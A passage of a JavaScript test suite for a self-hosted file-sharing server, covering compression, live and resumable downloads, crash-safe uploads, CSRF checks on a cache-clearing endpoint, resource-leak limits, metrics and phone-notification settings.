  const { cursor } = (await s.req('GET', '/api/items', { headers: h })).json;
  await sleep(300);
  await s.stop();
  s = await startServer('p2restart', 8791, { keep: true });
  try {
    const r = (await s.req('GET', `/api/items?since=${cursor}`, { headers: h })).json;
    assert.equal(r.delta, false);
    assert.equal(r.items.length, 1);
    assert.notEqual(r.cursor, cursor);
  } finally { await s.stop(); }
});

test('P3: JSON over 1 KB is gzipped when asked; static files get brotli and immutable versioned URLs', async () => {
  const s = await startServer('p3', 8791);
  try {
    const h = app(s.key, 'p3dev000001', 'Dev', 'android');
    for (let i = 0; i < 20; i++) await sendText(s, h, `text number ${i} `.repeat(20));
    const plain = await s.req('GET', '/api/items', { headers: h, raw: true });
    assert.equal(plain.headers['content-encoding'], undefined);
    assert.equal(Number(plain.headers['content-length']), plain.body.length, 'JSON has a Content-Length');
    const gz = await s.req('GET', '/api/items', { headers: { ...h, 'Accept-Encoding': 'gzip, deflate, br' }, raw: true });
    assert.equal(gz.headers['content-encoding'], 'gzip');
    assert.equal(gz.headers.vary, 'Accept-Encoding');
    assert.ok(gz.body.length < plain.body.length / 3);
    assert.deepEqual(JSON.parse(zlib.gunzipSync(gz.body)), JSON.parse(plain.body));
    const small = await s.req('GET', '/api/me', { headers: { ...h, 'Accept-Encoding': 'gzip' } });
    assert.equal(small.headers['content-encoding'], undefined, 'under 1 KB: as is');
    const refused = await s.req('GET', '/api/items', { headers: { ...h, 'Accept-Encoding': 'gzip;q=0, identity' } });
    assert.equal(refused.headers['content-encoding'], undefined, 'q=0 means no');
    const file = await upload(s, h, 'big.txt', Buffer.from('compressible '.repeat(10_000)));
    const dl = await s.req('GET', `/api/file/${file.id}`, { headers: { ...h, 'Accept-Encoding': 'gzip' }, raw: true });
    assert.equal(dl.headers['content-encoding'], undefined, 'file bodies are never compressed');
    const ev = await openEvents(s.port, { ...h, 'Accept-Encoding': 'gzip' });
    await ev.wait('hello');
    assert.equal(ev.res.headers['content-encoding'], undefined, 'nor event streams');
    ev.close();
    // Static files: brotli (made in the background at start), versioned URLs served as immutable.
    let index;
    await waitFor(async () => (index = await s.req('GET', '/', { headers: { 'Accept-Encoding': 'gzip, br' }, raw: true })).headers['content-encoding'] === 'br', 5000);
    const html = zlib.brotliDecompressSync(index.body).toString('utf8');
    assert.equal(index.headers['cache-control'], 'no-cache');
    const m = /src="app\.js\?v=([a-f0-9]{10})"/.exec(html);
    assert.ok(m, 'scripts are referenced with ?v=<hash>');
    const appJs = fs.readFileSync(path.join(ROOT, 'public', 'app.js'));
    assert.equal(m[1], crypto.createHash('sha256').update(appJs).digest('hex').slice(0, 10), 'the first 10 hex digits of the SHA-256');
    assert.match(html, /href="style\.css\?v=[a-f0-9]{10}"/);
    assert.doesNotMatch(html, /download\/android\?v=|#i-[a-z-]+\?v=/, 'routes and anchors stay as they are');
    const versioned = await s.req('GET', `/app.js?v=${m[1]}`, { raw: true });
    assert.equal(versioned.headers['cache-control'], 'public, max-age=31536000, immutable');
    assert.equal(Buffer.compare(versioned.body, appJs), 0);
    assert.equal((await s.req('GET', '/app.js')).headers['cache-control'], 'no-cache');
    assert.equal((await s.req('GET', '/app.js?v=0000000000')).headers['cache-control'], 'no-cache', 'an old version is not immutable');
    const again = await s.req('GET', '/', { headers: { 'If-None-Match': index.headers.etag } });
    assert.equal(again.status, 304);
  } finally { await s.stop(); }
});

test('P4: a file can be downloaded while it arrives; cut off on cancel or stall; If-Range works across the finish', async () => {
  const s = await startServer('p4', 8791);
  try {
    const K = s.key;
    const desk = app(K, 'p4desk00001', 'Desk', 'windows');
    const phone = app(K, 'p4phone0001', 'Phone', 'android');
    await s.req('GET', '/api/me', { headers: phone });
    const data = crypto.randomBytes(3 * 1024 * 1024);
    const MBy = 1024 * 1024;
    let init = await post(s, '/api/uploads', { name: 'movie.mp4', size: data.length, to: ['p4phone0001'] }, desk);
    let id = init.json.id;
    assert.equal((await s.req('GET', `/api/file/${id}`)).status, 401, 'the same sign-in rules');
    assert.equal((await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: desk, body: data.subarray(0, MBy) })).json.offset, MBy);
    const head = await s.req('HEAD', `/api/file/${id}`, { headers: phone });
    assert.equal(head.status, 200);
    assert.equal(Number(head.headers['content-length']), data.length);
    const live = await streamGet(s.port, `/api/file/${id}`, phone);
    assert.equal(live.status, 200);
    assert.equal(Number(live.headers['content-length']), data.length, 'the final size up front');
    const etag = live.headers.etag;
    assert.equal(etag, `"f-${id}-${data.length}"`);
    await waitFor(() => live.bytes >= MBy, 3000);
    await sleep(200);
    assert.equal(live.bytes, MBy, 'only what has arrived');
    await s.req('PUT', `/api/uploads/${id}?offset=${MBy}`, { headers: desk, body: data.subarray(MBy, 2 * MBy) });
    await waitFor(() => live.bytes >= 2 * MBy, 3000);
    const done = await s.req('PUT', `/api/uploads/${id}?offset=${2 * MBy}`, { headers: desk, body: data.subarray(2 * MBy) });
    assert.equal(done.status, 201);
    let got = await live.done;
    assert.ok(got.complete);
    assert.equal(Buffer.compare(got.body, data), 0, 'every byte, in order');
    const finished = await s.req('HEAD', `/api/file/${id}`, { headers: phone });
    assert.equal(finished.headers.etag, etag, 'the same ETag before and after the finish');

    // A range beyond what has arrived waits for it; If-Range resumes across the finish.
    init = await post(s, '/api/uploads', { name: 'b.bin', size: data.length }, desk);
    id = init.json.id;
    await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: desk, body: data.subarray(0, 100_000) });
    const ahead = await streamGet(s.port, `/api/file/${id}`, { ...phone, Range: 'bytes=2000000-2999999' });
    assert.equal(ahead.status, 206);
    assert.equal(ahead.headers['content-range'], `bytes 2000000-2999999/${data.length}`);
    const part = await streamGet(s.port, `/api/file/${id}`, { ...phone, Range: 'bytes=0-49999' });
    got = await part.done;
    assert.equal(Buffer.compare(got.body, data.subarray(0, 50_000)), 0);
    await sleep(200);
    assert.equal(ahead.bytes, 0, 'waiting for bytes that are not there yet');
    await s.req('PUT', `/api/uploads/${id}?offset=100000`, { headers: desk, body: data.subarray(100_000) });
    got = await ahead.done;
    assert.equal(Buffer.compare(got.body, data.subarray(2_000_000, 3_000_000)), 0);
    const resumed = await s.req('GET', `/api/file/${id}`, { headers: { ...phone, Range: 'bytes=50000-', 'If-Range': part.headers.etag }, raw: true });
    assert.equal(resumed.status, 206, 'If-Range with the ETag from the live download');
    assert.equal(Buffer.compare(resumed.body, data.subarray(50_000)), 0);

    // Cancelled: cut off. Stalled for 60 s (1.5 s in tests): cut off.
    init = await post(s, '/api/uploads', { name: 'c.bin', size: data.length }, desk);
    id = init.json.id;
    await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: desk, body: data.subarray(0, 200_000) });
    const cancelled = await streamGet(s.port, `/api/file/${id}`, phone);
    await waitFor(() => cancelled.bytes >= 200_000, 3000);
    assert.equal((await s.req('DELETE', `/api/uploads/${id}`, { headers: desk })).status, 204);
    got = await cancelled.done;
    assert.equal(got.complete, false);
    assert.equal(got.body.length, 200_000);
    assert.equal((await s.req('GET', `/api/file/${id}`, { headers: phone })).status, 404);
    init = await post(s, '/api/uploads', { name: 'd.bin', size: data.length }, desk);
    id = init.json.id;
    await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: desk, body: data.subarray(0, 300_000) });
    const stalled = await streamGet(s.port, `/api/file/${id}`, phone);
    const t0 = Date.now();
    got = await stalled.done;
    assert.equal(got.complete, false);
    assert.equal(got.body.length, 300_000);
    assert.ok(Date.now() - t0 >= 1400, 'cut off only after the idle time');
    await s.req('DELETE', `/api/uploads/${id}`, { headers: desk });
    await sleep(200);
    assert.doesNotMatch(s.out, /Request failed/, 'no server error logged');
  } finally { await s.stop(); }
});

test('P5: one PUT may carry the rest of a file, and an interrupted PUT keeps what arrived', async () => {
  const s = await startServer('p5', 8791);
  try {
    const h = app(s.key, 'p5dev000001', 'Dev', 'windows');
    const info = (await s.req('GET', '/api/info', { headers: h })).json;
    for (const f of ['stream-modes', 'items-since', 'gzip', 'live-download', 'big-chunks', 'clear-cache']) assert.ok(info.features.includes(f), f);
    assert.equal(info.chunkSize, 8 * 1024 * 1024);
    assert.equal(info.maxChunkSize, info.maxUpload);
    const data = crypto.randomBytes(20 * 1024 * 1024); // more than one 8 MB chunk
    let init = await post(s, '/api/uploads', { name: 'whole.bin', size: data.length }, h);
    assert.equal(init.json.maxChunkSize, info.maxUpload);
    let r = await s.req('PUT', `/api/uploads/${init.json.id}?offset=0`, { headers: h, body: data });
    assert.equal(r.status, 201, 'the whole file in one PUT');
    // Interrupted after 2 MB: those bytes stay, and the rest follows from the offset the server reports.
    init = await post(s, '/api/uploads', { name: 'cut.bin', size: data.length }, h);
    const id = init.json.id;
    const cut = stalledPut(s.port, `/api/uploads/${id}?offset=0`, h, data.length, data.subarray(0, 2 * 1024 * 1024));
    await waitFor(async () => (await s.req('GET', `/api/uploads/${id}`, { headers: h })).json.offset === 2 * 1024 * 1024 || null, 5000).catch(() => {});
    await cut.done;
    const offset = (await s.req('GET', `/api/uploads/${id}`, { headers: h })).json.offset;
    assert.equal(offset, 2 * 1024 * 1024, 'every byte that arrived was kept');
    r = await s.req('PUT', `/api/uploads/${id}?offset=${offset}`, { headers: h, body: data.subarray(offset) });
    assert.equal(r.status, 201);
    const dl = await s.req('GET', `/api/file/${id}`, { headers: h, raw: true });
    assert.equal(Buffer.compare(dl.body, data), 0);
  } finally { await s.stop(); }
});

test('P5 CLI: big files go up in big chunks (about 4 s each, at least 64 MB) when the server allows them', async () => {
  const s = await startServer('p5cli', 8791);
  try {
    const home = homeDir('p5cli');
    const file = path.join(TMP, 'p5cli-80mb.bin');
    fs.writeFileSync(file, crypto.randomBytes(80 * 1024 * 1024));
    const r = await cli(['send', file], { home, env: { BEAM_URL: `http://127.0.0.1:${s.port}`, BEAM_KEY: s.key } });
    fs.rmSync(file, { force: true });
    assert.equal(r.code, 0, r.out);
    const h = app(s.key, 'p5clicheck1', 'Check', 'windows');
    assert.equal((await s.req('GET', '/api/metrics', { headers: h })).json.requests.putChunk.count, 2, '64 MB, then the rest: not ten 8 MB chunks');
    assert.equal((await s.req('GET', '/api/items', { headers: h })).json.items[0].size, 80 * 1024 * 1024);
  } finally { await s.stop(); }
});

test('Uploads resume from their last fsynced point after a crash, never from a tail that may be zeros', async () => {
  let s = await startServer('durable', 8791);
  const h = app(s.key, 'durdev00001', 'Dev', 'windows');
  const data = crypto.randomBytes(3 * 1024 * 1024);
  const MBy = 1024 * 1024;
  const id = (await post(s, '/api/uploads', { name: 'crash.bin', size: data.length }, h)).json.id;
  // 1 MB: past the checkpoint size (256 KB in tests), so this PUT fsyncs and saves a checkpoint.
  let r = await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: h, body: data.subarray(0, MBy) });
  assert.equal(r.json.offset, MBy);
  // 100 KB more at once: under both limits, so not fsynced yet (the reply says where to go on from).
  r = await s.req('PUT', `/api/uploads/${id}?offset=${MBy}`, { headers: h, body: data.subarray(MBy, MBy + 100_000) });
  assert.equal(r.json.offset, MBy + 100_000);
  assert.equal(JSON.parse(fs.readFileSync(path.join(s.data, 'uploads', `${id}.json`), 'utf8')).synced, MBy, 'the checkpoint is the last fsynced offset');
  // A power cut: the process dies, and past the checkpoint the file holds zeros.
  s.child.kill('SIGKILL');
  await s.exited;
  const part = path.join(s.data, 'uploads', `${id}.part`);
  fs.truncateSync(part, MBy);
  fs.appendFileSync(part, Buffer.alloc(300_000));
  s = await startServer('durable', 8791, { keep: true });
  try {
    assert.equal((await s.req('GET', `/api/uploads/${id}`, { headers: h })).json.offset, MBy, 'goes on from the checkpoint');
    assert.equal(fs.statSync(part).size, MBy, 'the doubtful tail is cut off');
    assert.match(s.out, /goes on from its last saved point/);
    r = await s.req('PUT', `/api/uploads/${id}?offset=${MBy + 100_000}`, { headers: h, body: data.subarray(MBy + 100_000, MBy + 110_000) });
    assert.equal(r.status, 409, 'a client that goes on from the old reply learns the durable offset');
    assert.equal(r.json.offset, MBy);
    r = await s.req('PUT', `/api/uploads/${id}?offset=${MBy}`, { headers: h, body: data.subarray(MBy) });
    assert.equal(r.status, 201);
    const dl = await s.req('GET', `/api/file/${id}`, { headers: h, raw: true });
    assert.equal(Buffer.compare(dl.body, data), 0, 'every byte as sent');
    // A clean stop makes whatever arrived durable, so a restart doesn't cut anything off.
    const id2 = (await post(s, '/api/uploads', { name: 'stop.bin', size: 500_000 }, h)).json.id;
    assert.equal((await s.req('PUT', `/api/uploads/${id2}?offset=0`, { headers: h, body: data.subarray(0, 100_000) })).json.offset, 100_000);
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${s.key}` } });
    await s.exited;
    s = await startServer('durable', 8791, { keep: true });
    assert.equal((await s.req('GET', `/api/uploads/${id2}`, { headers: h })).json.offset, 100_000);
  } finally { await s.stop(); }
});

test('A chunk refused before its body is read closes the connection: a 64 MB PUT at the wrong offset is not read', async () => {
  const s = await startServer('refuse', 8791);
  try {
    const h = app(s.key, 'refusedev01', 'Dev', 'windows');
    const size = 64 * 1024 * 1024;
    const id = (await post(s, '/api/uploads', { name: 'big.bin', size }, h)).json.id;
    const block = Buffer.alloc(1024 * 1024, 7);
    const t0 = Date.now();
    const result = await new Promise(resolve => {
      let written = 0;
      let status = 'reset'; // (the connection may be cut while the client is still sending, before it reads the 409)
      let connection = null;
      const done = () => resolve({ status, connection, ms: Date.now() - t0 });
      const r = http.request({
        host: '127.0.0.1', port: s.port, method: 'PUT', path: `/api/uploads/${id}?offset=12345`, agent: false,
        headers: { ...h, 'Content-Type': 'application/octet-stream', 'Content-Length': size },
      }, res => {
        status = res.statusCode;
        connection = res.headers.connection;
        res.resume();
        res.on('end', done);
      });
      r.on('error', done);
      const pump = () => {
        while (written < size) {
          written += block.length;
          if (!r.write(block)) return r.once('drain', pump);
        }
        r.end();
      };
      pump();
    });
    assert.ok(result.status === 409 || result.status === 'reset', `${result.status}`);
    if (result.status === 409) assert.equal(result.connection, 'close');
    assert.ok(result.ms < 3000, `answered in ${result.ms} ms`);
    await sleep(300);
    const read = (await s.req('GET', '/api/metrics', { headers: h })).json.requests.putChunk.bytesIn;
    assert.ok(read < 16 * 1024 * 1024, `the server read ${read} bytes of the 64 MB`);
    assert.equal((await s.req('GET', `/api/uploads/${id}`, { headers: h })).json.offset, 0, 'the upload is untouched');
    // A refused JSON request that was read in full keeps its connection (only unread bodies close it).
    const agent = new http.Agent({ keepAlive: true, maxSockets: 1 });
    const ask = () => new Promise(resolve => {
      const r = http.request({ host: '127.0.0.1', port: s.port, method: 'POST', path: '/api/uploads', agent, headers: json(h) }, res => {
        res.resume();
        res.on('end', () => resolve({ status: res.statusCode, reused: r.reusedSocket, connection: res.headers.connection }));
      });
      r.end(JSON.stringify({ name: 'x', size: -1 }));
    });
    assert.equal((await ask()).status, 400);
    const again = await ask();
    assert.equal(again.status, 400);
    assert.ok(again.reused, 'kept alive');
    agent.destroy();
  } finally { await s.stop(); }
});

test('Every 401 names its Beam (serverId) and clears nothing; POST /api/clear-cache clears the browser cache, same-origin only', async () => {
  const s = await startServer('clear401', 8791);
  try {
    const K = s.key;
    const { serverId } = (await s.req('GET', '/api/hello')).json;
    const refused = async (label, headers) => {
      const r = await s.req('GET', '/api/me', { headers });
      assert.equal(r.status, 401, label);
      assert.equal(r.json.serverId, serverId, `${label}: the 401 names the Beam that sent it`);
      assert.equal(r.headers['clear-site-data'], undefined, `${label}: a 401 clears nothing by itself`);
    };
    await refused('no credentials', {});
    await refused('an unknown token', { Authorization: 'Bearer bt_nosuchtoken0000000000000000000000000000000' });
    await refused('a stale cookie', cookie('bt_stalecookie000000000000000000000000000000', 'clearbr0001'));
    let r = await s.req('POST', '/api/text', { headers: { ...cookie(K), 'Content-Type': 'application/json', Origin: 'https://elsewhere.example' }, body: '{"text":"x"}' });
    assert.equal(r.status, 403);
    assert.equal(r.headers['clear-site-data'], undefined, 'nor a 403');
    // After "sign out all other devices" the old master key is refused: still a plain 401.
    assert.equal((await post(s, '/api/security/sign-out-others', {}, app(K, 'clearapp001', 'Desk'))).status, 200);
    await refused('a revoked master key', app(K, 'clearapp002', 'Laptop'));
    // The page asks for the cache to go once it has confirmed the 401 and wiped its own data.
    r = await s.req('POST', '/api/clear-cache', { headers: { 'Sec-Fetch-Site': 'same-origin' } });
    assert.equal(r.status, 204);
    assert.equal(r.headers['clear-site-data'], '"cache"');
    assert.equal(r.headers['cache-control'], 'no-store');
    assert.equal((await s.req('POST', '/api/clear-cache')).status, 204, 'no fetch metadata (not a browser): allowed, it only affects the caller');
    for (const [label, headers] of [['cross-site', { 'Sec-Fetch-Site': 'cross-site' }], ['same-site', { 'Sec-Fetch-Site': 'same-site' }], ['typed address', { 'Sec-Fetch-Site': 'none' }], ['foreign origin', { Origin: 'https://elsewhere.example' }]]) {
      r = await s.req('POST', '/api/clear-cache', { headers });
      assert.equal(r.status, 403, label);
      assert.equal(r.json.reason, 'csrf', label);
      assert.equal(r.headers['clear-site-data'], undefined, label);
    }
    assert.equal((await s.req('GET', '/api/clear-cache')).status, 401, 'only POST');
  } finally { await s.stop(); }
});

test('P4: a live download that stops reading never has the upload piled up in memory for it', async () => {
  const s = await startServer('p4paused', 8791);
  try {
    const K = s.key;
    const desk = app(K, 'p4pdesk0001', 'Desk', 'windows', from('100.64.84.1'));
    const pc = app(K, 'p4ppc000001', 'Far PC', 'windows', from('100.64.84.2'));
    await s.req('GET', '/api/me', { headers: pc });
    const memory = async () => (await s.req('GET', '/api/metrics', { headers: desk })).json.process.external;
    const before = await memory();
    const size = 256 * 1024 * 1024;
    const id = (await post(s, '/api/uploads', { name: 'big.bin', size, to: ['p4ppc000001'] }, desk)).json.id;
    // The far PC starts the live download, then stops reading (a slow link): its socket fills up while 256 MB
    // arrive at loopback speed.
    const reader = await new Promise((resolve, reject) => {
      const r = http.request({ host: '127.0.0.1', port: s.port, path: `/api/file/${id}`, headers: pc, agent: false }, res => { res.pause(); resolve(r); });
      r.on('error', () => {});
      r.on('error', reject);
      r.end();
    });
    const put = new Promise((resolve, reject) => {
      const r = http.request({ host: '127.0.0.1', port: s.port, method: 'PUT', path: `/api/uploads/${id}?offset=0`, agent: false, headers: { ...desk, 'Content-Type': 'application/octet-stream', 'Content-Length': size } }, res => { res.resume(); res.on('end', () => resolve(res.statusCode)); });
      r.on('error', reject);
      const block = Buffer.alloc(1024 * 1024, 3);
      let sent = 0;
      const pump = () => { while (sent < size) { sent += block.length; if (!r.write(block)) return r.once('drain', pump); } r.end(); };
      pump();
    });
    let peak = before;
    let finished = false;
    put.then(() => { finished = true; }, () => { finished = true; });
    while (!finished) {
      peak = Math.max(peak, await memory());
      await sleep(100);
    }
    assert.equal(await put, 201, 'a reader that stops never slows the upload down');
    const grew = (peak - before) / 1024 / 1024;
    assert.ok(grew < 128, `the server's memory grew by ${Math.round(grew)} MB for a 256 MB upload`);
    assert.doesNotMatch(s.out, /MaxListenersExceeded/);
    reader.destroy();
  } finally { await s.stop(); }
});

test('Store: a send during a burst of other changes waits for one save, not for the burst to end', async () => {
  const s = await startServer('storeburst', 8791, { env: { BEAM_MAX_ITEMS: '2000' } });
  try {
    const K = s.key;
    const desk = app(K, 'sbdesk00001', 'Desk', 'windows', from('100.64.85.1'));
    const phone = app(K, 'sbphone0001', 'Phone', 'android', from('100.64.85.2'));
    await s.req('GET', '/api/me', { headers: phone });
    const ids = [];
    for (let i = 0; i < 400; i++) ids.push((await sendText(s, desk, `backlog ${i} `.repeat(200), ['sbphone0001'])).id);
    let next = 0;
    const acker = async () => { while (next < ids.length) await s.req('POST', `/api/items/${ids[next++]}/ack`, { headers: phone }); };
    const t0 = Date.now();
    const burst = Promise.all(Array.from({ length: 6 }, acker)).then(() => Date.now() - t0);
    await sleep(50);
    const sends = [];
    while (next < ids.length - 40) {
      const t = Date.now();
      await sendText(s, desk, 'while the phone catches up');
      sends.push(Date.now() - t);
    }
    const burstMs = await burst;
    sends.sort((a, b) => a - b);
    const median = sends[sends.length >> 1];
    assert.ok(median < Math.max(150, burstMs / 4), `a send took ${median} ms (median of ${sends.length}) during a ${burstMs} ms burst of acks`);
  } finally { await s.stop(); }
});

test('Keep-alive outlasts the 90 s that tailscaled keeps an idle connection', async () => {
  const s = await startServer('keepalive', 8791);
  try {
    const agent = new http.Agent({ keepAlive: true });
    const header = await new Promise((resolve, reject) => {
      http.get({ host: '127.0.0.1', port: s.port, path: '/api/hello', agent }, res => { res.resume(); resolve(res.headers['keep-alive']); }).on('error', reject);
    });
    agent.destroy();
    assert.equal(header, 'timeout=100');
  } finally { await s.stop(); }
});

// The server process's open OS handles (files, sockets…), or null where that can't be counted.
function openHandles(pid) {
  if (IS_WIN) return Number(execFileSync('powershell.exe', ['-NoProfile', '-Command', `(Get-Process -Id ${pid}).HandleCount`], { windowsHide: true }).toString().trim());
  if (process.platform === 'linux') return fs.readdirSync(`/proc/${pid}/fd`).length;
  return null;
}

test('P4: live downloads the client drops release their file at once (no leaked handles), also after a cancel', async () => {
  const s = await startServer('liveleak', 8791);
  try {
    const K = s.key;
    const desk = app(K, 'lkdesk00001', 'Desk', 'windows', from('100.64.86.1'));
    const pc = app(K, 'lkpc0000001', 'PC', 'windows', from('100.64.86.2'));
    await s.req('GET', '/api/me', { headers: pc });
    const MBy = 1024 * 1024;
    const id = (await post(s, '/api/uploads', { name: 'big.bin', size: 128 * MBy }, desk)).json.id;
    assert.equal((await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: { ...desk, 'Content-Type': 'application/octet-stream' }, body: Buffer.alloc(64 * MBy, 1) })).status, 200);
    await sleep(500);
    const before = openHandles(s.child.pid);
    // 150 live readers each take a few MB of the 64 MB that arrived, then hang up (some while the server is between
    // a disk read and its write: the case that used to leave the request waiting forever with the file open).
    for (let i = 0; i < 150; i++) {
      const stopAt = (1 + (i % 7)) * MBy + ((i * 7919) % MBy);
      await new Promise(resolve => {
        const r = http.request({ host: '127.0.0.1', port: s.port, path: `/api/file/${id}`, headers: pc, agent: false }, res => {
          let got = 0;
          res.on('data', c => { got += c.length; if (got >= stopAt) { r.destroy(); resolve(); } });
          res.on('close', resolve);
        });
        r.on('error', () => resolve());
        r.end();
      });
    }
    await sleep(1500);
    if (before !== null) {
      const after = openHandles(s.child.pid);
      assert.ok(after - before <= 10, `server handles ${before} -> ${after} after 150 dropped live downloads`);
    }
    assert.equal((await s.req('DELETE', `/api/uploads/${id}`, { headers: desk })).status, 204);
    await sleep(1000);
    if (before !== null) {
      const cancelled = openHandles(s.child.pid);
      assert.ok(cancelled - before <= 10, `server handles ${before} -> ${cancelled} after the upload was cancelled`);
    }
    assert.doesNotMatch(s.out, /Request failed|MaxListenersExceeded/);
  } finally { await s.stop(); }
});

test('P6: metrics: process, requests per route, streams and saves, for owners', async () => {
  const s = await startServer('p6', 8791);
  try {
    const h = app(s.key, 'p6dev000001', 'Dev', 'android');
    const ev = await openEvents(s.port, h, '/api/events?mode=background');
    await ev.wait('hello');
    await sendText(s, h, 'measure me');
    await s.req('GET', '/api/items', { headers: h });
    await sleep(300);
    assert.equal((await s.req('GET', '/api/metrics')).status, 401);
    let m = (await s.req('GET', '/api/metrics', { headers: h })).json;
    assert.ok(m.process.rss > 0 && m.process.heapUsed > 0 && m.process.cpu.user > 0 && m.uptime >= 0);
    assert.ok(m.process.loop.utilization > 0);
    assert.equal(m.process.loop.p50, null, 'delay is sampled only once someone asks');
    assert.equal(m.requests.listItems.count, 1);
    assert.ok(m.requests.listItems.p50 > 0 && m.requests.listItems.p95 >= m.requests.listItems.p50);
    assert.ok(m.requests.listItems.bytes > 0);
    assert.ok(m.requests.postText.bytesIn > 0);
    assert.equal(m.requests.events, undefined, 'streams are counted apart');
    const st = m.streams.find(x => x.device === 'p6dev000001');
    assert.equal(st.mode, 'background');
    assert.equal(st.ping, 180);
    assert.ok(st.writes >= 1 && st.bytes > 0 && st.events >= 1);
    assert.ok(m.store.writes >= 1 && m.store.fsyncs >= 1 && m.store.files['items.json'].bytes > 0);
    await sleep(300);
    m = (await s.req('GET', '/api/metrics', { headers: h })).json;
    assert.ok(m.process.loop.p50 >= 0 && m.process.loop.p99 >= m.process.loop.p50, 'sampling now');
    ev.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- 1.5 phone notifications (plan/notify.md)

// A phone, two PCs (the desktop shows phone notifications once switched on, the laptop doesn't) on separate machines.
async function notifySetup(name, opts = {}) {
  const s = await startServer(name, 8791, opts);
  const K = s.key;
  const phone = app(K, 'ntphone0001', 'Robin Phone', 'android', { ...from('100.64.87.1'), 'X-Beam-App-Version': '1.5.0' });
  const desk = app(K, 'ntdesk00001', 'Desktop', 'windows', from('100.64.87.2'));
  const laptop = app(K, 'ntlaptop001', 'Laptop', 'windows', from('100.64.87.3'));
  for (const h of [phone, desk, laptop]) await s.req('GET', '/api/me', { headers: h });
  const on = (h, value = true) => s.req('PUT', '/api/devices/me/settings', { headers: json(h), body: JSON.stringify({ phoneNotifications: value }) });
  return { s, K, phone, desk, laptop, on };
}

const note = (fields = {}) => ({
  app: 'com.whatsapp', appName: 'WhatsApp', icon: null, title: 'Mom', text: 'Dinner at 7?', lines: ['Mom: Dinner at 7?'],
  conversation: 'Family', when: 1790723000000, silent: false,
  actions: [{ id: 'a0', title: 'Reply', reply: true }, { id: 'a1', title: 'Mark as read' }], ...fields,
});
const putNote = (s, h, key, body) => s.req('PUT', `/api/phone/notifications/${key}`, { headers: json(h), body: JSON.stringify(body) });
const PNG_SIG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
const png = (seed, size = 200) => { const b = Buffer.alloc(size, seed & 255); PNG_SIG.copy(b); b.writeUInt32BE(seed, 8); return b; };
const sha256 = b => crypto.createHash('sha256').update(b).digest('hex');

test('1.5 Device setting: phoneNotifications is off by default, any device sets it for any device, validated, saved', async () => {
  const { s, phone, desk, on } = await notifySetup('nt-settings');
  try {
    let list = (await s.req('GET', '/api/devices', { headers: desk })).json.devices;
    assert.ok(list.every(d => d.settings?.phoneNotifications === false), 'off by default, for every device');
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');
    assert.equal((await on(desk)).status, 204);
    await ev.wait('devices', d => d.devices.find(x => x.id === 'ntdesk00001')?.settings.phoneNotifications === true);
    assert.equal((await s.req('PUT', '/api/devices/ntlaptop001/settings', { headers: json(phone), body: JSON.stringify({ phoneNotifications: true }) })).status, 204, 'set for another device');
    list = (await s.req('GET', '/api/devices', { headers: desk })).json.devices;
    assert.equal(list.find(d => d.id === 'ntlaptop001').settings.phoneNotifications, true);
    for (const bad of [{ nope: true }, { phoneNotifications: 'yes' }, {}, { phoneNotifications: true, extra: 1 }]) {
      assert.equal((await s.req('PUT', '/api/devices/me/settings', { headers: json(desk), body: JSON.stringify(bad) })).status, 400, JSON.stringify(bad));
    }
    assert.equal((await s.req('PUT', '/api/devices/nosuchdevice1/settings', { headers: json(desk), body: '{"phoneNotifications":true}' })).status, 404);
    assert.ok((await s.req('GET', '/api/info', { headers: desk })).json.features.includes('phone-notifications'));
    assert.match(s.out, /Desktop shows phone notifications now/);
    await sleep(300);
    const saved = JSON.parse(fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8'));
    assert.equal(saved.ntdesk00001.settings.phoneNotifications, true, 'a device setting, kept with the device');
    ev.close();
  } finally { await s.stop(); }
});

test('1.5 A device whose switch is flipped elsewhere follows at once on a background stream; off drops what it shows', async () => {
  const { s, phone, desk, laptop } = await notifySetup('nt-follow');
  try {
    const deskEv = await openEvents(s.port, desk, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [deskEv, lapEv]) await e.wait('hello');
    await sleep(400);
    const lapBefore = lapEv.events.length;
    const set = value => s.req('PUT', '/api/devices/ntdesk00001/settings', { headers: json(phone), body: JSON.stringify({ phoneNotifications: value }) });
    await set(true); // from the phone
    await deskEv.wait('devices', d => d.devices.find(x => x.id === 'ntdesk00001')?.settings.phoneNotifications === true, 1500);
    await putNote(s, phone, 'k1', note());
    await deskEv.wait('notification', d => d.id === 'ntphone0001/k1', 1000);
    await set(false);
    await deskEv.wait('notification-removed', d => d.all === true && d.device === undefined, 1000);
    await deskEv.wait('devices', d => d.devices.find(x => x.id === 'ntdesk00001')?.settings.phoneNotifications === false, 1500);
    await sleep(300);
    assert.equal(lapEv.events.length, lapBefore, "another device's background stream isn't woken for it");
    deskEv.close();
    lapEv.close();
  } finally { await s.stop(); }
});

test("1.5 A device's switch change reaches it at once and nothing older follows: a devices event held from before is dropped", async () => {
  const { s, phone, desk, laptop, on } = await notifySetup('nt-stale');
  try {
    const deskEv = await openEvents(s.port, desk, '/api/events?mode=background');
    await deskEv.wait('hello');
    const lapEv = await openEvents(s.port, laptop); // the laptop comes online: a devices event the desk's stream holds
    await lapEv.wait('hello');
    await sleep(500);
    assert.ok(!deskEv.events.some(e => e.event === 'devices'), 'held (a background stream)');
    const deskShows = e => e.data.devices.find(x => x.id === 'ntdesk00001').settings.phoneNotifications;
    // On from the desk itself (its tray checkbox); the first notification follows within the 300 ms the device list
    // waits. It must not bring the held list (desk off) after the change.
    let before = deskEv.events.length;
    assert.equal((await on(desk)).status, 204);
    assert.equal((await putNote(s, phone, 'k1', note())).status, 204);
    await deskEv.wait('notification', d => d.id === 'ntphone0001/k1', 1000);
    let after = deskEv.events.slice(before);
    assert.equal(after[0].event, 'devices', 'the new device list first, at once');
    assert.ok(after.filter(e => e.event === 'devices').every(e => deskShows(e) === true), 'nothing from before the change');
    // The 300 ms list is held again (desk on). Off from another device: only what's new reaches the desk.
    await sleep(500);
    before = deskEv.events.length;
